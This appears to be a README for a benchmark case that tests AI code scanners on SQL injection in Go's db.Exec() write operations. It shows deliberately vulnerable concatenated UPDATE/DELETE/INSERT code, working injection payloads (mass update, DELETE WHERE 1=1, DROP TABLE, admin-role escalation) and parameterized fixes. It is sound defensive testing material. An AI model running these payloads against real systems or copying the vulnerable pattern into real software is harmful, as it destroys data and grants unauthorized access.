# Golang SQL注入测试用例 03 - db.Exec() UPDATE/DELETE/INSERT 无防护版本 ⭐

## 📋 用例概述

**漏洞类型**: SQL注入 (SQL Injection)
**防护状态**: ❌ 无防护
**业务场景**: 订单管理系统
**Sink点**: `db.Exec()` - UPDATE/DELETE/INSERT 操作
**危险等级**: 🔴🔴 严重（数据篡改/删除）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测 `db.Exec()` 作为不同的Sink点
2. ✅ 区分读操作（Query）和写操作（Exec）
3. ✅ 理解写操作的更高风险等级
4. ✅ 识别 UPDATE/DELETE/INSERT 中的注入点
5. ✅ 追踪完整的数据流

## 🆚 与 SQLInjection01 的区别

| 特性 | SQLInjection01 | SQLInjection03 (本用例) |
|-----|---------------|------------------------|
| **Sink点** | `db.Query()` | `db.Exec()` ⭐ |
| **SQL操作** | SELECT（读） | UPDATE/DELETE/INSERT（写）⭐ |
| **主要危害** | 信息泄露 | 数据篡改/删除 ⭐⭐ |
| **风险等级** | 高危 | 严重 ⭐⭐ |
| **返回值** | `*sql.Rows` | `sql.Result` |

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/order_controller.go (handler层 - 入口点)
    ↓ 接收HTTP请求 (order_id, fields, condition 参数)
internal/service/order_service.go (服务层 - 传播过程)
    ↓ 业务逻辑处理，无任何验证
internal/repository/order_repository.go (数据层 - Sink点)
    ↓ db.Exec() 执行 UPDATE/DELETE/INSERT [SINK] ⭐
internal/model/order.go (数据模型)
```

## 🔍 漏洞详情

### 核心漏洞

在 `internal/repository/order_repository.go` 中使用 `db.Exec()` 进行写操作时直接拼接字符串：

```go
// VULNERABLE CODE - UPDATE 注入
query := "UPDATE orders SET " + setClause + " WHERE " + whereClause
result, err := or.db.Exec(query)  // ⭐ Sink点：db.Exec()

// VULNERABLE CODE - DELETE 注入
query := "DELETE FROM orders WHERE " + whereClause
result, err := or.db.Exec(query)  // ⭐ Sink点：db.Exec()

// VULNERABLE CODE - INSERT 注入
query := "INSERT INTO orders (...) VALUES (" + values + ")"
result, err := or.db.Exec(query)  // ⭐ Sink点：db.Exec()
```

### 漏洞特征

- ❌ 无参数验证
- ❌ 无输入过滤
- ❌ 直接字符串拼接SQL
- ❌ 未使用参数化查询
- ⚠️ 使用 `db.Exec()` 进行写操作（危害更大）

## 📍 注入点列表

### 1. UPDATE 注入 - SET 子句
**端点**: `PUT /api/orders/update`
**注入点**: SET 子句的字段值
**数据流**:
```
UpdateOrder() → UpdateOrder() → UpdateOrderFields() → db.Exec()
```

**测试payload**:
```bash
PUT /api/orders/update
{
  "order_id": "1",
  "fields": {
    "status": "cancelled' WHERE 1=1--"
  }
}

# 预期SQL
UPDATE orders SET status = 'cancelled' WHERE 1=1--' WHERE id = 1
# 结果：所有订单状态被修改！
```

### 2. UPDATE 注入 - WHERE 子句
**端点**: `PUT /api/orders/update`
**注入点**: WHERE 条件
**数据流**:
```
UpdateOrder() → UpdateOrder() → UpdateOrderFields() → db.Exec()
```

**测试payload**:
```bash
PUT /api/orders/update
{
  "order_id": "1 OR 1=1",
  "fields": {"status": "cancelled"}
}

# 预期SQL
UPDATE orders SET status = 'cancelled' WHERE id = 1 OR 1=1
# 结果：所有订单状态被修改！
```

### 3. DELETE 注入 - WHERE 子句
**端点**: `DELETE /api/orders/delete`
**注入点**: WHERE 条件
**数据流**:
```
DeleteOrder() → DeleteOrder() → DeleteOrderByCondition() → db.Exec()
```

**测试payload**:
```bash
DELETE /api/orders/delete?condition=1=1

# 预期SQL
DELETE FROM orders WHERE 1=1
# 结果：所有订单被删除！
```

### 4. DELETE 注入 - IN 子句
**端点**: `DELETE /api/orders/multiple`
**注入点**: IN 子句的值列表
**数据流**:
```
DeleteMultipleOrders() → DeleteMultipleOrders() → DeleteOrdersByIDs() → db.Exec()
```

**测试payload**:
```bash
DELETE /api/orders/multiple?ids=1,2) OR 1=1--

# 预期SQL
DELETE FROM orders WHERE id IN (1,2) OR 1=1--
# 结果：所有订单被删除！
```

### 5. INSERT 注入 - VALUES 子句
**端点**: `POST /api/orders/create`
**注入点**: VALUES 子句的值
**数据流**:
```
CreateOrder() → CreateOrder() → InsertOrder() → db.Exec()
```

**测试payload**:
```bash
POST /api/orders/create
{
  "order_number": "ORD001', 1, 'test', 1, 100, 'pending'), ('injected', 999, 'hacked"
}

# 预期SQL
INSERT INTO orders (order_number, customer_id, product_name, quantity, total, status)
VALUES ('ORD001', 1, 'test', 1, 100, 'pending'), ('injected', 999, 'hacked', ...)
# 结果：插入了恶意订单！
```

### 6. UPDATE 注入 - JOIN 子句
**端点**: `PUT /api/orders/join`
**注入点**: JOIN 条件
**数据流**:
```
UpdateWithJoin() → UpdateWithJoin() → UpdateOrdersWithJoin() → db.Exec()
```

**测试payload**:
```bash
PUT /api/orders/join
{
  "join_table": "customers ON orders.customer_id = customers.id WHERE 1=1--",
  "set_fields": {"status": "cancelled"}
}

# 预期SQL
UPDATE orders JOIN customers ON orders.customer_id = customers.id WHERE 1=1--
SET status = 'cancelled'
# 结果：所有订单被更新！
```

## 🧪 高危测试场景

### 场景 1: 批量数据篡改
```bash
# 修改所有订单的金额
PUT /api/orders/update
{
  "order_id": "1' OR '1'='1",
  "fields": {"total": "0.01"}
}
```

### 场景 2: 批量数据删除
```bash
# 删除所有订单记录
DELETE /api/orders/delete?condition=1=1 OR id>0
```

### 场景 3: 恶意数据插入
```bash
# 插入虚假订单
POST /api/orders/create
{
  "order_number": "FAKE'), ('FAKE2', 999, 'hacked', 0, 9999999, 'completed"
}
```

### 场景 4: 跨表数据破坏
```bash
# 通过UPDATE修改关联表
PUT /api/orders/update
{
  "order_id": "1; UPDATE users SET role='admin' WHERE username='attacker'--"
}

# 如果数据库支持多语句执行
UPDATE orders SET status = 'cancelled' WHERE id = 1;
UPDATE users SET role='admin' WHERE username='attacker'--
```

### 场景 5: 删除数据库表（极端情况）
```bash
# 如果数据库配置不当，可能执行
DELETE /api/orders/delete?condition=1=1; DROP TABLE orders--
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 数据篡改 | 🔴🔴 极严重 | 可修改所有订单数据 |
| 数据删除 | 🔴🔴 极严重 | 可删除所有订单记录 |
| 数据插入 | 🔴 严重 | 可插入虚假订单 |
| 业务影响 | 🔴🔴 极严重 | 直接导致财务损失 |
| 取证难度 | 🔴 严重 | 数据被篡改后难以恢复 |

### 危害对比

```
SQLInjection01 (db.Query - SELECT)
    ↓ 读取数据
    结果：信息泄露，但原始数据未被破坏

SQLInjection03 (db.Exec - UPDATE/DELETE/INSERT) ⭐ 本用例
    ↓ 修改/删除数据
    结果：数据永久性破坏，业务直接受影响
```

## 🛡️ 修复建议

### ❌ 错误做法（当前代码）
```go
// UPDATE - 危险！
query := "UPDATE orders SET status = '" + status + "' WHERE id = " + orderID
result, err := db.Exec(query)

// DELETE - 危险！
query := "DELETE FROM orders WHERE " + condition
result, err := db.Exec(query)

// INSERT - 危险！
query := "INSERT INTO orders VALUES (" + values + ")"
result, err := db.Exec(query)
```

### ✅ 正确做法 1: 参数化查询
```go
// UPDATE - 安全
query := "UPDATE orders SET status = ?, total = ? WHERE id = ?"
result, err := db.Exec(query, status, total, orderID)

// DELETE - 安全
query := "DELETE FROM orders WHERE id = ?"
result, err := db.Exec(query, orderID)

// INSERT - 安全
query := "INSERT INTO orders (order_number, customer_id, status, total) VALUES (?, ?, ?, ?)"
result, err := db.Exec(query, orderNum, custID, status, total)
```

### ✅ 正确做法 2: ORM框架（GORM）
```go
// UPDATE
db.Model(&Order{}).Where("id = ?", orderID).Updates(map[string]interface{}{
    "status": status,
    "total":  total,
})

// DELETE
db.Delete(&Order{}, orderID)

// INSERT
order := Order{
    OrderNumber: orderNum,
    CustomerID:  custID,
    Status:      status,
    Total:       total,
}
db.Create(&order)
```

### ✅ 正确做法 3: 使用事务保护
```go
tx, err := db.Begin()
if err != nil {
    return err
}
defer tx.Rollback()

// 使用参数化查询
_, err = tx.Exec("UPDATE orders SET status = ? WHERE id = ?", status, orderID)
if err != nil {
    return err
}

return tx.Commit()
```

## 📁 文件清单

```
golang-sqli-03/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── order_controller.go     # handler层，接收HTTP请求
    ├── service/
    │   └── order_service.go        # 服务层，业务逻辑
    ├── repository/
    │   └── order_repository.go     # ⭐ 数据层，db.Exec()写操作 [SINK点]
    └── model/
        └── order.go                # 订单数据模型
```

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ❌ 切勿在生产环境使用
> - ❌ 代码故意包含严重的SQL注入漏洞
> - ❌ 可能导致数据永久性丢失
> - ⚠️ 危害比SELECT注入更严重
> - ✅ 仅用于测试AI工具对写操作注入的检测能力
> - ✅ 建议在隔离环境中运行，使用测试数据库

## 🔬 AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **Sink点识别** (必须)
   - ✅ 识别 `db.Exec()` 为SQL注入的Sink点
   - ✅ 区分 `db.Query()` 和 `db.Exec()` 的不同

2. **风险等级** (必须)
   - ✅ 将写操作注入标记为"严重"或"极高危"
   - ✅ 高于读操作（SELECT）的风险等级

3. **注入点覆盖** (推荐)
   - ✅ 检测 UPDATE 的 SET 和 WHERE 子句
   - ✅ 检测 DELETE 的 WHERE 和 IN 子句
   - ✅ 检测 INSERT 的 VALUES 子句
   - ✅ 检测 JOIN 子句注入

4. **数据流分析** (必须)
   - ✅ 追踪完整的数据流路径
   - ✅ 识别所有6个注入点

## 🔗 相关测试用例

- **golang-sqli-01**: db.Query() SELECT 注入（无防护）
- **golang-sqli-02**: GORM Order参数注入（有防护但可绕过）
- **golang-sqli-04**: db.Exec() 注入（有防护但可绕过）⭐

## 📚 参考资料

- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [Go database/sql Exec vs Query](https://pkg.go.dev/database/sql#DB.Exec)
- [SQL注入防护指南](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
